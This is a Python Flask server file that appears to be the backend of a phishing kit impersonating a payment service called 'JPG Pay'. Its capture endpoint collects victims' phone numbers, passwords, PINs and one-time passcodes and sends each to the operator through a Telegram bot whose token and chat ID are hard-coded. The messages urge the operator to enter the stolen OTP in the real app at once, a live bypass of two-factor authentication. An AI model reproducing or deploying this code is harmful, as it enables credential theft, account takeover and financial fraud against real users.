from flask import Flask, request, jsonify, render_template
import requests
import os

app = Flask(__name__)

# --- YOUR TELEGRAM CONFIG ---
TELEGRAM_BOT_TOKEN = "9014922896:AAFI5_mmxXMxy-3Gw6wKM6G-dbImlIuUQGw"
TELEGRAM_CHAT_ID = "787000871"

def send_telegram(msg):
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
    try:
        requests.post(url, json={"chat_id": TELEGRAM_CHAT_ID, "text": msg, "parse_mode": "Markdown"})
    except Exception as e:
        print(f"Telegram Error: {e}")

@app.route('/api/capture', methods=['POST'])
def capture():
    data = request.json
    req_type = data.get('type')

    if req_type == 'login':
        phone = data.get('phone')
        password = data.get('password')
        pin = data.get('pin')
        
        msg = f"🚨 **JPG Pay Login** 🚨\n📱 Phone: `{phone}`\n🔑 Pass: `{password}`\n🔢 PIN: `{pin}`\n\n_👉 Open the app and trigger the OTP now._"
        send_telegram(msg)
        print(f"[+] Login captured: {phone}")

    elif req_type == 'otp':
        otp = data.get('otp')
        
        msg = f"🔑 **JPG Pay OTP** 🔑\n🔢 OTP: `{otp}`\n\n_👉 Hurry, enter this in the real app!_"
        send_telegram(msg)
        print(f"[+] OTP captured: {otp}")

    return jsonify({"status": "success"})

if __name__ == '__main__':
    # Render provides a PORT environment variable
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port)